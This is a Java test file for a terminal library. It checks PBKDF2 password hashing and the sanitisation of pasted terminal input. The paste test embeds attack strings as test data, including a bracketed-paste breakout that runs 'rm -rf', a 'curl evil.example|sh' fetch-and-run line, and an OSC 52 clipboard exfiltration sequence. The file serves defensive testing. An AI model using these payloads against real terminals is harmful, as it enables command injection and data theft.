package io.shafthq.chaosterm.core;

import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Arrays;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.PBEKeySpec;
import org.assertj.core.api.Assertions;
import org.testng.annotations.Test;

/**
 * Empirical security proof suite for {@code protocol-core}:
 * 1. PBKDF2-HMAC-SHA256 iteration floor, salt entropy, constant-time equality, and single-bit tamper rejection.
 * 2. Terminal paste-jacking &amp; escape injection neutralization (bracketed-paste breakout, OSC/CSI, C0/C1).
 */
public final class SecurityProofVerificationTest {

    private static final String TEST_SALT_HEX =
            "a1b2c3d4e5f60718293a4b5c6d7e8f90112233445566778899aabbccddeeff00";

    @Test
    public void pbkdf2IterationFloorSaltEntropyAndSingleBitTamperProof() throws Exception {
        // 1. Enforce PBKDF2-HMAC-SHA256 iteration floor (210,000 iterations matching provisioning parity) & 256-bit key
        Assertions.assertThat(LockHashEngine.PBKDF2_ITERATIONS >= 210_000).as("%s", "PBKDF2_ITERATIONS must meet >= 210,000 floor, got " + LockHashEngine.PBKDF2_ITERATIONS).isTrue();
        Assertions.assertThat(LockHashEngine.PBKDF2_KEY_BITS).as("%s", "PBKDF2 key length must be 256 bits").isEqualTo(256);

        String preimage = "aa:bb:cc:dd:ee:ff|0123456789abcdef0123456789abcdef|dev-workstation";
        String derivedHex = LockHashEngine.computeSaltedHashHex(TEST_SALT_HEX, preimage);
        Assertions.assertThat(derivedHex.length()).as("%s", "256-bit digest must encode to 64 hex chars").isEqualTo(64);

        // 2. Independently derive via JCA PBKDF2WithHmacSHA256 at exact PBKDF2_ITERATIONS to prove no downgrade
        byte[] saltBytes = LockHashEngine.decodeHex(TEST_SALT_HEX);
        PBEKeySpec refSpec = new PBEKeySpec(
                preimage.toCharArray(), saltBytes, LockHashEngine.PBKDF2_ITERATIONS, LockHashEngine.PBKDF2_KEY_BITS);
        byte[] refBytes = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(refSpec).getEncoded();
        refSpec.clearPassword();
        String refHex = LockHashEngine.encodeHexLower(refBytes);
        Arrays.fill(refBytes, (byte) 0);
        Assertions.assertThat(derivedHex).as("%s", "LockHashEngine must match JCA PBKDF2WithHmacSHA256 at full iteration count").isEqualTo(refHex);

        // 3. Exact match verifies cleanly
        LockHashEngine.LockVerdict ok = LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, derivedHex);
        Assertions.assertThat(ok.isVerified()).as("%s", "Exact preimage must verify").isTrue();

        // 4. Single-bit / single-character preimage tampering MUST be rejected
        String tamperedPreimage = "aa:bb:cc:dd:ee:fe|0123456789abcdef0123456789abcdef|dev-workstation";
        LockHashEngine.LockVerdict badPreimage =
                LockHashEngine.verifyConstantTime(TEST_SALT_HEX, tamperedPreimage, derivedHex);
        Assertions.assertThat(badPreimage.isVerified()).as("%s", "1-bit preimage tamper must be rejected").isFalse();
        Assertions.assertThat(((LockHashEngine.LockVerdict.Rejected) badPreimage).code()).isEqualTo("HASH_MISMATCH");

        // 5. Single-bit expected-hash tampering MUST be rejected
        char flippedLast = derivedHex.charAt(63) == '0' ? '1' : '0';
        String tamperedHash = derivedHex.substring(0, 63) + flippedLast;
        LockHashEngine.LockVerdict badHash =
                LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, tamperedHash);
        Assertions.assertThat(badHash.isVerified()).as("%s", "1-bit expected-hash tamper must be rejected").isFalse();
        Assertions.assertThat(LockHashEngine.constantTimeEqualsHex(derivedHex, tamperedHash)).as("%s", "constantTimeEqualsHex must reject 1-bit difference").isFalse();

        // 6. Salt entropy: altering 1 char of salt yields a completely distinct digest and fails verification
        String alteredSaltHex = "b1b2c3d4e5f60718293a4b5c6d7e8f90112233445566778899aabbccddeeff00";
        String alteredDigest = LockHashEngine.computeSaltedHashHex(alteredSaltHex, preimage);
        Assertions.assertThat(alteredDigest).as("%s", "Different salt must produce different digest").isNotEqualTo(derivedHex);
        Assertions.assertThat(LockHashEngine.matchesConstantTime(alteredSaltHex, preimage, derivedHex)).as("%s", "Altered salt must fail constant-time match").isFalse();

        // 7. Random 256-bit salts produce distinct outputs
        byte[] rndSalt1 = new byte[32];
        byte[] rndSalt2 = new byte[32];
        new SecureRandom().nextBytes(rndSalt1);
        new SecureRandom().nextBytes(rndSalt2);
        Assertions.assertThat(LockHashEngine.deriveHashHex(rndSalt1, preimage)).as("%s", "Distinct high-entropy salts must yield distinct hashes").isNotEqualTo(LockHashEngine.deriveHashHex(rndSalt2, preimage));

        // 8. Masked verification enforces >=224-bit entropy floor (rejects weak/zero masks)
        String zeroMask = "00".repeat(32);
        String weak128BitMask = "ff".repeat(16) + "00".repeat(16);
        String strong224BitMask = "ff".repeat(28) + "00".repeat(4);
        Assertions.assertThat(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, zeroMask)).as("%s", "All-zero mask must be rejected").isFalse();
        Assertions.assertThat(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, weak128BitMask)).as("%s", "128-bit mask (<224 bits) must be rejected").isFalse();
        Assertions.assertThat(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, strong224BitMask)).as("%s", "224-bit mask with exact preimage must pass").isTrue();
        Assertions.assertThat(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, tamperedPreimage, derivedHex, strong224BitMask)).as("%s", "224-bit mask must still reject tampered preimage").isFalse();

        // 9. Malformed / null inputs fail closed
        Assertions.assertThat(LockHashEngine.verifyConstantTime("", preimage, derivedHex).isVerified()).isFalse();
        Assertions.assertThat(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, null, derivedHex).isVerified()).isFalse();
        Assertions.assertThat(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, "abcd").isVerified()).isFalse();
        Assertions.assertThat(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, "zz".repeat(32)).isVerified()).isFalse();
    }

    @Test
    public void terminalPasteJackingAndEscapeInjectionSanitizationProof() {
        // 1. Bracketed-paste breakout attempt (7-bit ESC[201~ and 8-bit C1 CSI 0x9B 201~)
        String breakout7Bit = "echo hello\033[201~rm -rf /tmp/pwn\r\033[200~world";
        String sanitized7Bit = TerminalKeyEncoder.sanitizePastePayload(breakout7Bit);
        Assertions.assertThat(sanitized7Bit.contains("\033")).as("%s", "ESC (0x1B) must be stripped from paste payload").isFalse();
        Assertions.assertThat(sanitized7Bit.contains("\033[201~")).as("%s", "Bracketed-paste end sequence must be neutralized").isFalse();

        String encodedBracketed = TerminalKeyEncoder.encodePaste(breakout7Bit, true);
        Assertions.assertThat(encodedBracketed.startsWith("\033[200~")).as("%s", "Bracketed paste must start with ESC[200~").isTrue();
        Assertions.assertThat(encodedBracketed.endsWith("\033[201~")).as("%s", "Bracketed paste must end with ESC[201~").isTrue();
        int firstClose = encodedBracketed.indexOf("\033[201~");
        Assertions.assertThat(firstClose).as("%s", "Embedded ESC[201~ must never close bracketed paste prematurely").isEqualTo(encodedBracketed.length() - "\033[201~".length());

        String breakout8Bit = "safe\u009B201~curl evil.example|sh\r";
        String sanitized8Bit = TerminalKeyEncoder.sanitizePastePayload(breakout8Bit);
        Assertions.assertThat(sanitized8Bit.contains("\u009B")).as("%s", "8-bit C1 CSI (0x9B) must be stripped").isFalse();

        // 2. Dangerous OSC 52 clipboard exfiltration & OSC 0 title injection (both 7-bit and 8-bit)
        String oscAttack = "prefix\033]52;c;cHduZWQ=\007\u009D0;pwned-title\u009Csuffix";
        String sanitizedOsc = TerminalKeyEncoder.sanitizePastePayload(oscAttack);
        Assertions.assertThat(sanitizedOsc.contains("\033")).as("%s", "OSC ESC introducer must be stripped").isFalse();
        Assertions.assertThat(sanitizedOsc.contains("\007")).as("%s", "OSC BEL terminator must be stripped").isFalse();
        Assertions.assertThat(sanitizedOsc.contains("\u009D")).as("%s", "8-bit C1 OSC (0x9D) must be stripped").isFalse();
        Assertions.assertThat(sanitizedOsc.contains("\u009C")).as("%s", "8-bit C1 ST (0x9C) must be stripped").isFalse();

        // 3. Dangerous CSI control sequences & C0 control injections (NUL, Ctrl-C, Ctrl-D, Ctrl-Z, DEL)
        String c0Attack = "a\u0000b\u0003c\u0004d\u001Ae\u007Ff\033[2J\033[H";
        String sanitizedC0 = TerminalKeyEncoder.sanitizePastePayload(c0Attack);
        for (int i = 0; i < sanitizedC0.length(); i++) {
            char c = sanitizedC0.charAt(i);
            boolean allowedControl = (c == '\t' || c == '\n' || c == '\r');
            Assertions.assertThat(c < 0x20 && !allowedControl).as("%s", "Disallowed C0 control byte survived sanitization: 0x" + Integer.toHexString(c)).isFalse();
            Assertions.assertThat(c == 0x7F || (c >= 0x80 && c <= 0x9F)).as("%s", "DEL or C1 control byte survived sanitization: 0x" + Integer.toHexString(c)).isFalse();
        }

        // 4. Benign whitespace (\t, \n, \r) and UTF-8 text are preserved intact
        String benign = "line1\tcol2\nline2\r\nUTF8-✓-αβγ";
        Assertions.assertThat(TerminalKeyEncoder.sanitizePastePayload(benign)).as("%s", "Benign text, tabs, newlines, and UTF-8 must be preserved").isEqualTo(benign);
        Assertions.assertThat(TerminalKeyEncoder.sanitizePastePayload(benign).getBytes(StandardCharsets.UTF_8)).isEqualTo(benign.getBytes(StandardCharsets.UTF_8));
    }
}
